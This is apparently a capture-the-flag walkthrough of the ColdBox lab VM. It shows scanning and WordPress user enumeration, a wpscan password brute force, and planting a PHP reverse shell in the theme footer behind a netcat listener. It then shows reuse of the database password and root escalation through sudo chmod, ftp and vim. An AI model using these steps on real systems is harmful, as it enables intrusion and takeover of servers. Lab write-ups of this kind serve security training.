#C0ldBox Lab
---
Lets start from scanning
`sudo netdiscover -r 192.168.0.0/24`

<img width="869" height="539" alt="image" src="https://github.com/user-attachments/assets/5c0a8135-0824-4f85-a839-6f17fad45286" />

Lets scan our target aggressively using -A and all ports -p-
`nmap -A -p- 192.168.0.15`

<img width="686" height="469" alt="image" src="https://github.com/user-attachments/assets/a44f0540-0e9d-4a45-8a13-3a0da28fbe8a" />

Here we got 2 ports opened
First one is 80 which is http webpage
Second one is 4512 which is aka hidden ssh XD
Lets enter the site

<img width="1408" height="714" alt="image" src="https://github.com/user-attachments/assets/1fd4f4c1-33da-4879-94e0-9911ffb24361" />

And immediately we can see that site powered by wordpress which can push us to scan it using some wpscan and gobuster
Lets begin with the brute some directories
gobuster dir -u http://192.168.0.15/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt

<img width="907" height="543" alt="image" src="https://github.com/user-attachments/assets/077d69e7-1458-4294-bc46-aaf15b8f8be7" />

We can see /hidden/ directory and wp-admin which is default directory on wordpress, lets open up /hidden/ and check whats inside of it

<img width="1712" height="925" alt="image" src="https://github.com/user-attachments/assets/d5fa6df4-5e66-4903-aaf6-d8aaff9ad548" />

I can assume that we have hugo as a username here and 2 other users
Scan our target using wpscan
wpscan --url http://192.168.0.15/ -e

<img width="1075" height="540" alt="image" src="https://github.com/user-attachments/assets/a2e3eeb9-17c2-4794-8efc-2f553e934b14" />

As we can see there is 3 users identified
Lets brute our c0ldd using the same wpscan tool
wpscan --url http://192.168.0.15/ -U c0ldd -P /usr/share/wordlists/rockyou.txt

<img width="891" height="445" alt="image" src="https://github.com/user-attachments/assets/24e71d53-e01e-4f22-a3ad-43025a144519" />
As we can see here is our admin account creds, lets use them to enter wordpress admin panel

<img width="606" height="640" alt="image" src="https://github.com/user-attachments/assets/21555f0e-d161-41b2-8993-a417de485493" />

And we are in

<img width="1737" height="804" alt="image" src="https://github.com/user-attachments/assets/ce324df1-444f-4646-91f7-8bf388b3b9df" />

As we know, wordpress has theme editor and we can modify footer header or smth else to get a reverse shell
Lets modify our footer

<img width="1713" height="899" alt="image" src="https://github.com/user-attachments/assets/ccf9edab-d38e-421d-8bd9-1d751c5bd21f" />


we can use this php revshell as an example
https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php
![[Pasted image 20260728191230.png]]
From here we need to change the port and ip to our's
In my case ill use netcat as a listener
nc -lnvp 3333
![[Pasted image 20260728191313.png]]
Then modify the rev shell
![[Pasted image 20260728191446.png]]
![[Pasted image 20260728191709.png]]
We got our shell, lets upgrade our shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
![[Pasted image 20260728192121.png]]
It gives us more flexibility
Lets analyze the wp content which is located /var/www/html
![[Pasted image 20260728192403.png]]
Lets analyze the wp-config.php
![[Pasted image 20260728192516.png]]
here we got a c0ldd password, but for the MySQL, maybe hes not well educated and hes using this password everywhere, lets try to su in it
`su c0ldd`
![[Pasted image 20260728192646.png]]
Yes he is
we are c0ldd now, lets start our privilege escalation
we have a file named user.txt lets read it
![[Pasted image 20260728193359.png]]
its default base64 
Lets decode it
![[Pasted image 20260728193445.png]]
![[Pasted image 20260728193453.png]]
lets see what we can run using sudo
sudo -l
![[Pasted image 20260728195901.png]]
As we can see, we can use vim, chmod, ftp as a sudo
you can use that site:
https://gtfobins.org/gtfobins
lets start with chmod 
LFILE=root
sudo chmod 6777 $LFILE
![[Pasted image 20260728201540.png]]
and here we got access to root folder
Second one will be ftp
![[Pasted image 20260728202024.png]]
so lets use
sudo ftp
!/bin/sh
![[Pasted image 20260728202142.png]]
and the last one is vim
![[Pasted image 20260728202357.png]]
![[Pasted image 20260728202404.png]]
Thats all
